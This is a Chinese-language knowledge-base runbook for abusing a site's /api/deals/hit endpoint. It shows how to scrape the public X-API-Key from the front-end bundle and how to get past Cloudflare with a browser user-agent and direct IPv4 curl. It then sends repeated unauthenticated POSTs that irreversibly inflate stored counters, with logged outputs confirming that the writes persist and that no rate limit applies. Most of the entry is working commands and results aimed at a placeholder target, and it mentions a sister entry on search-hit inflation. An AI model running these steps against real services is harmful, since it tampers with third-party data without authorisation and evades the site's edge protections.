# POST /api/deals/hit：前端公开 X-API-Key 即唯一门槛的零身份持久写入

> 形态：SPA + FastAPI 风格 `/api/*`；全站唯一准入判据是从前端主包明文取到的 64 位 `X-API-Key`。
> 该 key 随构建轮换，**每次必须现取**，不要抄死值。
> 同根因姊妹写口：kb#27448（`/api/search-hit` 热词刷量）；同一 key 的读面横向：kb#808。

## 0. 前置条件

- 无需账号、无需会话、无需 `Authorization` / Telegram initData。
- 必须 IPv4 直连：`curl --noproxy '*' -4`（走代理会 TLS 000/EOF 或改写响应，是最常见假阴性来源）。
- 必须带浏览器 UA，否则 Cloudflare 直接回 403 / 162B。
- **副作用是不可逆的**：该路由只有 POST，没有删除/清零方法，写进去的计数无法回收。先决定只发几发。

## 1. 现取 X-API-Key

```bash
BASE=https://<target>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

JS=$(curl -sS --noproxy '*' -4 -A "$UA" "$BASE/" | grep -oE '/simg/[^"]*web2\.app\.[0-9a-f]+\.js' | head -1)
curl -sS --noproxy '*' -4 -A "$UA" "$BASE$JS" -o app.js
K=$(grep -ohE '[a-f0-9]{64}' app.js | sort -u | head -1)
echo "$K"
```

交叉确认：同一构建内该 64 位值应多处出现且唯一；调用点形如
`fetch("/api/deals/hit",{method:"POST",headers:{"Content-Type":"application/json","X-API-Key":API_KEY||KEY},body:JSON.stringify({src:"web"})})`
—— **只发 X-API-Key、不发 Authorization**，说明服务端设计上就把它当匿名遥测口。

## 2. 三态基线（先排除边缘层伪造 200，再谈漏洞）

```bash
# a) 已知只读端点（无 key）→ 门在位
curl -sS --noproxy '*' -4 -A "$UA" "$BASE/api/store-status" -w '\n[%{http_code} %{size_download}]\n'
#   期望 403 / 50B  {"detail":"Access Denied. Invalid Authorization."}

# b) 随机路径（无 key）→ 排除 WAF/边缘对所有路径兜底
curl -sS --noproxy '*' -4 -A "$UA" "$BASE/api/zz-nope-<rand>" -w '\n[%{http_code} %{size_download}]\n'
#   期望 404 / 22B  {"detail":"Not Found"}

# c) 目标端点（无 key）
curl -sS --noproxy '*' -4 -A "$UA" -X POST -H 'Content-Type: application/json' \
     -d '{"src":"web"}' "$BASE/api/deals/hit" -w '\n[%{http_code} %{size_download}]\n'
#   期望 403 / 50B  与 (a) 同文案

# d) 目标端点（带 key）→ 进入业务层
curl -sS --noproxy '*' -4 -A "$UA" -X POST -H "X-API-Key: $K" \
     -H 'Content-Type: application/json' -d '{"src":"web"}' \
     "$BASE/api/deals/hit" -w '\n[%{http_code} %{size_download}]\n'
#   期望 200 / 51B {"success":true,"hits":{"mini":0,"web":N,"play":0}}
```

三态互异（200 / 403 / 404）才说明 200 是应用层真实响应；缺这一步容易把 CF 或反向代理的兜底页误判成漏洞。

## 3. 主判据：写入 + 回读自增

```bash
for i in 1 2 3; do
  curl -sS --noproxy '*' -4 -A "$UA" -X POST "$BASE/api/deals/hit" \
    -H "X-API-Key: $K" -H 'Content-Type: application/json' -d '{"src":"web"}' \
    -w '  [%{http_code} %{size_download}]\n'
done
```

实测形态：

```
200 / 51B {"success":true,"hits":{"mini":0,"web":2,"play":0}}
200 / 51B {"success":true,"hits":{"mini":0,"web":3,"play":0}}
200 / 51B {"success":true,"hits":{"mini":0,"web":4,"play":0}}
```

判定链（缺一步都不算成立）：

1. 无 key → 403，带 key → 200 ⇒ 中间件确实存在，缺口只在于 key 是前端公开常量；
2. **同一 body 连发，返回体计数单调 +1** ⇒ 是真实落库，不是静态回显；
3. 随机路径 404 与上述两态互异 ⇒ 排除边缘层统一伪造；
4. 无 429 / 无 `X-RateLimit-*` / 无 `Retry-After` ⇒ 无频控；
5. 相同请求重复有效 ⇒ 无幂等。

## 4. 边界（不要超卖）

- 可写字段只有 `{"mini","web","play"}` 三个整型计数；`src` 为自由字符串，非上述值时静态可见走默认分支，本轮未遍历。
- 不涉及订单、兑换凭证、余额、用户身份，**不能用于获卡或权限边界提升**。
- 该路由仅 POST（GET/PUT/PATCH/DELETE 均 405），无删除/清零 ⇒ 已写入的计数不可回收。
- 真实价值：证明「前端公开 key」使 X-API-Key 中间件在写侧等价于无门槛 —— 后续 worker 不应把"带 key 就 200 的写口"当作已判权。

## 5. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 403 / 162B（HTML） | 没带浏览器 UA，被 Cloudflare 挡 |
| TLS 000 / EOF / 响应被改写 | 走了代理。加 `--noproxy '*' -4` |
| 403 / 50B `Access Denied` | key 取错或用了旧构建的值，重新从线上 bundle 现取 |
| 200 但计数不动 | 可能打到了别的部署/缓存层；确认 `src` 命中存在的渠道，并检查是否被边缘缓存 |
| 200 且 `success:true` 但无自增证据 | 只看到受理不算数，必须回读 `hits.<渠道>` 并观察到逐发递增 |